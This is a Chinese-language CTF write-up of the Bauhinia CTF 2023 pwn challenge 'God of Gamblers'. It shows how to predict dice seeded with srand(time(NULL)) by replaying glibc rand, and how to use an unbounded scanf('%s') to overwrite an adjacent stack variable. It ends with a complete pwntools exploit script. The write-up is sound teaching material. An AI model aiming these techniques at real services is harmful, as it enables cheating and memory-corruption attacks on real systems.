# God of Gamblers — Writeup

## 题目信息
- 比赛：Bauhinia CTF 2023
- 类别：pwn (linux)
- 分值：50 / 45 solves (beginner-friendly)
- 作者：botton
- 连接方式：`nc target 9999`
- 附件：`chall` (ELF64, amd64, Full RELRO, Canary, NX, PIE)

> 来源：作者官方 writeup（botton），https://bott0n.github.io/posts/bauhiniactf2023-author-writeups/

## 程序行为概览

逆向 `chall`（或对照官方源码）可看出程序分为两阶段：

1. **骰子游戏 (main)**：初始余额 `$20`，目标 `$25,000,000`。每轮玩家下注 `bet`，并选择 `1=small` / `2=big`。程序 `rand()` 三个骰子 `d1,d2,d3`，和 `points = d1+d2+d3`。`3<=points<=9` 为 small，`10..18` 为 big。猜对 `balance += bet`，猜错 `balance -= bet`。当 `balance >= 25,000,000` 时进入下一阶段。
2. **Charity Gamble Tournament (tournament)**：从 `/dev/urandom` 读 8 字节到 `random_number`，然后 `scanf("%s", &guess)` 读取玩家猜测。若 `guess == random_number` 则调用 `win()` 打印 `flag.txt`。

关键源码片段：

```c
srand(time(NULL));            // ← 用 time(0) 作为种子，可预测

dice1 = rand() % 6 + 1;       // ← 三个骰子全部来自 rand()
dice2 = rand() % 6 + 1;
dice3 = rand() % 6 + 1;

// ... tournament ...
fread(&random_number, sizeof(unsigned long), 1, fp);  // 8 字节真随机
scanf("%s", &guess);                                  // ← 无长度限制的 %s
if (guess == random_number) { win(); }                // guess 与 random 紧邻
```

`guess` 与 `random_number` 在栈上紧邻（`guess` 在 `rbp-0x20`，`random_number` 在 `rbp-0x18`），各 8 字节，不相重叠。

## 漏洞 1：PRNG 预测（赌神本色）

骰子完全由 `rand()` 产生，而种子是 `srand(time(NULL))`。`time(0)` 是公开可知的当前秒数。只要在连接靶机的同一秒内，用**相同 libc** 的 `srand/rand` 复现这一随机序列，就能 100% 预测每轮骰子点数，从而每轮必胜。

策略：每轮把全部余额下注（`bet = balance`）并猜对方向，余额翻倍。从 $20 起算，约 21 轮即可达到 $25,000,000（`20 * 2^21 ≈ 4.19e7 >= 2.5e7`）。alarm 限时 60 秒，21 轮交互绰绰有余。

实现要点：
- 用 `ctypes.CDLL` 加载与靶机一致的 glibc（`/lib/x86_64-linux-gnu/libc.so.6`，Ubuntu 22.04）。**不同 libc 的 `rand` 算法/状态可能不同**，必须匹配。
- 在 `remote()` 建立连接的瞬间记录 `int(time.time())`，立刻 `libc.srand(t)`。要尽量减少连接与取时间之间的延迟（同一秒）。
- 每轮按 `libc.rand()%6+1` 取三个骰子，求和判断 small/big，把该方向作为 `guess` 发送。

## 漏洞 2：`scanf("%s")` 栈溢出 → 让 `guess == random_number`

进入 `tournament()` 后，看似要猜中 8 字节 `/dev/urandom` 真随机（不可能）。但 `scanf("%s", &guess)` 没有长度限制，且 `guess` 紧邻 `random_number`：

栈布局（`tournament` 栈帧）：
```
rbp-0x20 : guess          (8 bytes)  ← scanf 写入起点
rbp-0x18 : random_number  (8 bytes)  ← urandom 读入，紧接 guess 之后
rbp-0x10 : FILE* fp       (8 bytes)  ← 已 fclose，可被破坏
rbp-0x08 : canary         (8 bytes)
```

比较是 `cmp [rbp-0x20], [rbp-0x18]`（均为 8 字节 qword）。

**技巧**：发送 **16 个相同的非空白字节**（如 `b"A"*16`）。`scanf("%s")` 把前 8 字节写入 `guess`，后 8 字节溢出覆盖 `random_number`（随后的 `'\0'` 落到 `rbp-0x10` 的 `fp` 槽位，已无影响，且够不着 canary）。于是 `guess == random_number == 0x4141414141414141`，比较相等，触发 `win()` 打印 flag。

注意 `%s` 会在遇到空白字符停止，因此 payload 不能含空格/换行/制表符；纯 `A` 即可。

## 完整解题流程（step-by-step）

1. 用 pwntools 连接：`p = remote('target', 9999)`。
2. 连接成功后立即 `t = int(time.time())`，并 `libc.srand(t)` 复刻靶机的随机序列。
3. 循环 21 次：
   - `d1 = libc.rand()%6+1; d2 = libc.rand()%6+1; d3 = libc.rand()%6+1`
   - `pts = d1+d2+d3`；`choice = 2 if pts>=10 else 1`
   - `sendlineafter("Enter your bet (or enter 0 to quit): ", str(balance))`
   - `sendlineafter("Enter 1 for small or 2 for big: ", str(choice))`
   - `balance *= 2`
4. 此时 `balance >= 25000000`，程序打印 `Congratulations, you have reached the goal...` 并进入 `tournament()`。
5. 看到 `Enter your guess:` 后，发送 `b"A"*16`（16 个相同字节，可加换行）。
6. 程序输出 `You are the god of gamblers!` / `Here is your flag!` 并打印 flag。
7. 提交 flag 到 `flag_checker`。

## 验证 / 排错要点

- **随机序列对不上**：最常见原因是 libc 不匹配或 `time` 取值与靶机不在同一秒。解决：使用靶机同款 glibc（Ubuntu 22.04 的 `/lib/x86_64-linux-gnu/libc.so.6`）；在 `remote()` 调用前/后尽可能贴近地取 `time()`；必要时对 `t` 与 `t-1`、`t+1` 各试一次。
- **`bet > balance` 被拒**：每轮只下注 `balance`（全押），不会超过余额。
- **`bet <= 0` 直接退出**：不要输入 0 或负数；如需中途退出按规则输入 0。
- **第二阶段发送 payload**：必须是 16 个相同、非空白字节；不要多到能覆盖 canary（>16 字节会破坏 `fp`，再长会撞 canary 触发 `__stack_chk_fail`）。`b"A"*16` 正好。
- **时区/时钟漂移**：靶机时钟可能与本机有秒级偏差，必要时循环尝试 `t` 附近的若干秒。

## Exploit 脚本

```python
from pwn import *
import ctypes, time, sys

# 靶机信息（本题本地环境）
HOST = 'target'
PORT = 9999

context.arch = 'amd64'
context.log_level = 'info'

p = remote(HOST, PORT)

# --- 复刻靶机 srand(time(0)) 的随机序列 ---
# 必须使用与靶机一致 (Ubuntu 22.04) 的 glibc
libc = ctypes.CDLL('/lib/x86_64-linux-gnu/libc.so.6')
libc.srand.argtypes = [ctypes.c_uint]
libc.rand.restype = ctypes.c_int

t = int(time.time())          # 在连接建立的同一秒取时间
libc.srand(t)

def predict():
    r1 = libc.rand() % 6 + 1
    r2 = libc.rand() % 6 + 1
    r3 = libc.rand() % 6 + 1
    pts = r1 + r2 + r3
    return 2 if pts >= 10 else 1   # 2=big, 1=small

# --- 阶段一：骰子游戏，21 轮全押必胜 ---
balance = 20
for i in range(21):
    p.sendlineafter(b'Enter your bet (or enter 0 to quit): ', str(balance).encode())
    p.sendlineafter(b'Enter 1 for small or 2 for big: ', str(predict()).encode())
    balance *= 2
    # 可选：p.recvuntil(b'Your balance is now $')

# --- 阶段二：Charity Gamble，%s 溢出让 guess == random_number ---
p.recvuntil(b'Enter your guess:')
p.sendline(b'A' * 16)        # 前 8 字节 -> guess，后 8 字节 -> 覆盖 random_number，二者相等

p.interactive()
# 预期输出：You are the god of gamblers! / Here is your flag! / ***REDACTED***
```

## Flag

提交格式形如 `***REDACTED***`（实际 flag 由靶机 `/flag.txt` 决定，运行 exploit 即可获得）。

## 关键知识点小结
- `srand(time(0))` + `rand()` 的伪随机可被同种子复现 → "赌神" 必胜。
- `scanf("%s")` 无边界 → 相邻栈变量可被覆盖；本题利用 `guess` 与 `random_number` 紧邻，用 16 个相同字节让二者相等。
- 不需要绕过 canary / NX / PIE / Full RELRO —— 溢出量刚好 16 字节，够不到 canary。